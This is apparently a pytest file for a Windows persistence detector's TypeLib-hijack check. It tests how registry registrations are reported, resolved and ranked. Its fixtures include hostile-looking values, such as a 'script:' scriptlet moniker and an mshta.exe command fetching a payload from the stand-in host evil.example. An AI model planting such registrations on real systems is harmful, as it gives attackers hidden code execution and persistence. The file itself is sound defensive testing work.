"""Tests for the TypeLibHijack check."""

from __future__ import annotations

from typing import TYPE_CHECKING

import pytest
from pyrsistencesniper.core.models import AccessLevel, Finding, Severity
from pyrsistencesniper.plugins.windows.T1546.typelib_hijack import TypeLibHijack
from pyrsistencesniper.windows.context import UserProfile
from pyrsistencesniper.windows.resolver import WindowsResolver

from .conftest import (
    make_node,
    make_plugin,
    make_user_profiles,
    setup_filesystem,
    setup_keys,
    setup_usrclass_only,
    shipped_profile,
)

if TYPE_CHECKING:
    from pathlib import Path

    from pyrsistencesniper.windows.registry import RegistryNode

_CHECK_ID = TypeLibHijack.definition.id
_INTERNET_CONTROLS_LIBID = "{EAB22AC0-30C1-11CF-A7EB-0000C05BAE0B}"
_ALICE_INTERNET_CONTROLS_KEY = (
    rf"HKU\alice\Software\Classes\TypeLib\{_INTERNET_CONTROLS_LIBID}\1.1"
)
_ALICE_WIN32_REGISTRATION = rf"{_ALICE_INTERNET_CONTROLS_KEY}\0\win32"
_SCRIPTLET_MONIKER = "script:https://evil.example/payload.sct"
_USER_LIBRARY = r"C:\Users\alice\AppData\Local\evil.tlb"


def _alice_plugin(tmp_path: Path) -> object:
    """Build the plugin over one profile whose UsrClass.dat was collected."""
    return make_plugin(
        TypeLibHijack, tmp_path, user_profiles=make_user_profiles("alice")
    )


def _typelib_key(libraries: dict[str, str], *, lcid: str = "0") -> RegistryNode:
    """Build a TypeLib key registering Internet Controls 1.1, a library per platform."""
    platform_nodes = {
        platform: make_node(name=platform, values={"(Default)": library})
        for platform, library in libraries.items()
    }
    lcid_node = make_node(name=lcid, children=platform_nodes)
    version_node = make_node(name="1.1", children={lcid: lcid_node})
    libid_node = make_node(
        name=_INTERNET_CONTROLS_LIBID, children={"1.1": version_node}
    )
    return make_node(children={_INTERNET_CONTROLS_LIBID: libid_node})


def _registered(tmp_path: Path, library: str, *, lcid: str = "0") -> object:
    """Build the plugin over alice's UsrClass.dat registering one win32 library."""
    plugin = _alice_plugin(tmp_path)
    setup_usrclass_only(
        plugin, {"TypeLib": _typelib_key({"win32": library}, lcid=lcid)}
    )
    return plugin


def _shipped_severity(finding: Finding) -> Severity:
    """Return the severity the shipped profile gives a finding of this check."""
    return shipped_profile().policy_for(_CHECK_ID).classify(finding)


def test_script_moniker_registration_is_reported(tmp_path: Path) -> None:
    """A script: moniker in a user's TypeLib key is a row of the user's access."""
    findings = _registered(tmp_path, _SCRIPTLET_MONIKER).run()

    assert [
        (finding.path, finding.value, finding.access_gained) for finding in findings
    ] == [(_ALICE_WIN32_REGISTRATION, _SCRIPTLET_MONIKER, AccessLevel.USER)]


@pytest.mark.parametrize(
    "library",
    [
        _USER_LIBRARY,
        r"C:\Windows\System32\stdole2.tlb",
        r"C:\Users\Public\Program Files\payload.dll",
    ],
    ids=["user_folder", "system_folder", "program_files_folder_under_public"],
)
def test_registration_is_reported_wherever_its_library_lies(
    tmp_path: Path, library: str
) -> None:
    """Every registered library is a row, a System32 one too; the profile ranks them."""
    findings = _registered(tmp_path, library).run()

    assert [(finding.path, finding.value) for finding in findings] == [
        (_ALICE_WIN32_REGISTRATION, library)
    ]


def test_registration_under_a_locale_lcid_is_reported(tmp_path: Path) -> None:
    """A registration below a localised LCID key such as 409 is read and reported."""
    findings = _registered(tmp_path, _USER_LIBRARY, lcid="409").run()

    assert [(finding.path, finding.value) for finding in findings] == [
        (rf"{_ALICE_INTERNET_CONTROLS_KEY}\409\win32", _USER_LIBRARY)
    ]


def test_blank_registration_yields_no_row(tmp_path: Path) -> None:
    """A platform key whose default value is blank names no library."""
    assert _registered(tmp_path, "   ").run() == []


def test_typelib_is_read_at_the_root_of_usrclass_dat(tmp_path: Path) -> None:
    """UsrClass.dat's root is the user's classes key, so TypeLib sits at the root."""
    plugin = _alice_plugin(tmp_path)
    setup_usrclass_only(
        plugin,
        {r"Software\Classes\TypeLib": _typelib_key({"win32": _SCRIPTLET_MONIKER})},
    )

    assert plugin.run() == []


def test_both_platforms_of_one_library_are_reported(tmp_path: Path) -> None:
    """A library registered for win32 and for win64 yields a row for each."""
    plugin = _alice_plugin(tmp_path)
    setup_usrclass_only(
        plugin,
        {"TypeLib": _typelib_key({"win32": r"C:\a32.tlb", "win64": r"C:\a64.tlb"})},
    )

    assert [(finding.path, finding.value) for finding in plugin.run()] == [
        (_ALICE_WIN32_REGISTRATION, r"C:\a32.tlb"),
        (rf"{_ALICE_INTERNET_CONTROLS_KEY}\0\win64", r"C:\a64.tlb"),
    ]


def test_image_without_profiles_reports_nothing(tmp_path: Path) -> None:
    """An image with no user profiles produces no findings."""
    assert make_plugin(TypeLibHijack, tmp_path).run() == []


def test_profile_without_usrclass_is_skipped(tmp_path: Path) -> None:
    """A profile collected without its UsrClass.dat yields no row."""
    profile = UserProfile(
        username="alice",
        profile_path=tmp_path / "Users" / "alice",
        ntuser_path=tmp_path / "NTUSER.DAT",
    )
    plugin = make_plugin(TypeLibHijack, tmp_path, user_profiles=[profile])
    setup_keys(plugin, {"TypeLib": _typelib_key({"win32": _USER_LIBRARY})})

    assert plugin.run() == []


def test_description_says_a_user_registration_takes_precedence(
    tmp_path: Path,
) -> None:
    """The row says a user's registration outranks the machine's for that library."""
    (finding,) = _registered(tmp_path, _USER_LIBRARY).run()

    assert finding.description == (
        "A TypeLib entry under HKCU\\Software\\Classes\\TypeLib takes precedence "
        "over any machine-wide registration of the same library, so a user can "
        "point a type library at any file or scriptlet without administrator "
        "rights."
    )


def test_embedded_library_resolves_to_the_image_file(tmp_path: Path) -> None:
    """A library named by a PE resource index resolves to the PE file itself."""
    registered = r"C:\Users\alice\AppData\Local\Microsoft\OneDrive\OneDrive.exe\1"

    (finding,) = _registered(tmp_path, registered).run()

    assert (finding.value, finding.resolve_target) == (
        registered,
        r"C:\Users\alice\AppData\Local\Microsoft\OneDrive\OneDrive.exe",
    )


@pytest.mark.parametrize(
    ("registered", "expected"),
    [
        pytest.param(r"C:\evil\lib.dll\2", r"C:\evil\lib.dll", id="ascii_index"),
        pytest.param(
            "C:\\evil\\lib.dll\\\u0661",
            "C:\\evil\\lib.dll\\\u0661",
            id="arabic_indic_digit",
        ),
        pytest.param(
            "C:\\evil\\lib.dll\\\uff12",
            "C:\\evil\\lib.dll\\\uff12",
            id="fullwidth_digit",
        ),
    ],
)
def test_only_a_trailing_ascii_index_is_stripped(
    tmp_path: Path, registered: str, expected: str
) -> None:
    """oleaut32 parses the index with wcstol, so other digits stay in the file name."""
    (finding,) = _registered(tmp_path, registered).run()

    assert finding.resolve_target == expected


def test_environment_variable_expanded_for_resolution(tmp_path: Path) -> None:
    """A library under %SystemRoot% resolves below the image's Windows folder."""
    registered = r"%SystemRoot%\System32\stdole2.tlb"

    (finding,) = _registered(tmp_path, registered).run()

    assert (finding.value, finding.resolve_target) == (
        registered,
        r"Windows\System32\stdole2.tlb",
    )


def test_user_environment_variable_expanded_for_the_owning_profile(
    tmp_path: Path,
) -> None:
    """A per-user variable expands against the profile the hive belongs to."""
    (finding,) = _registered(tmp_path, r"%LOCALAPPDATA%\evil.dll").run()

    assert finding.resolve_target == r"Users\alice\AppData\Local\evil.dll"


def test_plain_library_path_resolves_unchanged(tmp_path: Path) -> None:
    """A standalone .tlb path carries no resource index to strip."""
    (finding,) = _registered(tmp_path, _USER_LIBRARY).run()

    assert finding.resolve_target == _USER_LIBRARY


def test_registered_file_is_the_one_resolution_inspects(tmp_path: Path) -> None:
    """Resolution finds the registered library in the image, and no command line."""
    plugin = _registered(tmp_path, _USER_LIBRARY)
    setup_filesystem(plugin, {r"Users\alice\AppData\Local\evil.tlb": b"MSFT"})

    (finding,) = plugin.run()
    resolved = WindowsResolver(plugin.filesystem).resolve(finding)

    assert (finding.command, resolved.exists) == ("", True)


def test_script_moniker_has_no_file_to_resolve(tmp_path: Path) -> None:
    """A script: moniker names no file, so resolution finds and notes nothing."""
    plugin = _registered(tmp_path, _SCRIPTLET_MONIKER)

    (finding,) = plugin.run()
    resolved = WindowsResolver(plugin.filesystem).resolve(finding)

    assert (finding.command, finding.resolve_target) == ("", "")
    assert (resolved.exists, resolved.triage_notes) == (None, "")


def test_command_line_in_a_registration_gets_no_launcher(tmp_path: Path) -> None:
    """LoadTypeLib opens the value as a file; a command line in it gets no launcher."""
    plugin = _registered(
        tmp_path, r"C:\Windows\System32\mshta.exe https://evil.example/payload.hta"
    )

    (finding,) = plugin.run()
    resolved = WindowsResolver(plugin.filesystem).resolve(finding)

    assert (resolved.launcher, resolved.is_lolbin) == ("", False)


def test_signed_system_library_is_allowed_by_the_shipped_profile() -> None:
    """A Microsoft-signed type library ranks as info under the shipped profile."""
    finding = Finding(
        path=_ALICE_WIN32_REGISTRATION,
        value=r"%SystemRoot%\System32\stdole2.tlb",
        check_id=_CHECK_ID,
        signer="Microsoft Windows",
    )

    assert _shipped_severity(finding) is Severity.INFO


def test_unsigned_library_in_a_system_path_stays_medium() -> None:
    """An unsigned library below a writable System32 subfolder stays at medium."""
    finding = Finding(
        path=_ALICE_WIN32_REGISTRATION,
        value=r"C:\Windows\System32\spool\drivers\color\payload.dll",
        check_id=_CHECK_ID,
        signer="",
    )

    assert _shipped_severity(finding) is Severity.MEDIUM


@pytest.mark.parametrize(
    ("library", "expected"),
    [
        pytest.param(
            r"C:\Users\alice\AppData\Local\Temp\Word8.0\MSForms.exd",
            Severity.INFO,
            id="word_forms_cache",
        ),
        pytest.param(
            r"C:\Users\alice\AppData\Local\Temp\Excel8.0\MSForms.exd",
            Severity.INFO,
            id="excel_forms_cache",
        ),
        pytest.param(
            r"C:\ProgramData\Evil\AppData\Local\Temp\Word8.0\MSForms.exd",
            Severity.MEDIUM,
            id="appdata_tail_under_another_folder",
        ),
        pytest.param(
            r"C:\Windows\Temp\Excel8.0\MSForms.exd",
            Severity.MEDIUM,
            id="machine_temp_folder",
        ),
        pytest.param(
            r"\\attacker\share\AppData\Local\Temp\Word8.0\MSForms.exd",
            Severity.MEDIUM,
            id="network_share",
        ),
    ],
)
def test_shipped_profile_allows_only_the_office_forms_cache_of_a_user(
    library: str, expected: Severity
) -> None:
    """Only the unsigned MSForms.exd that Office caches in a user's Temp is allowed."""
    finding = Finding(value=library, check_id=_CHECK_ID, signer="")

    assert _shipped_severity(finding) is expected
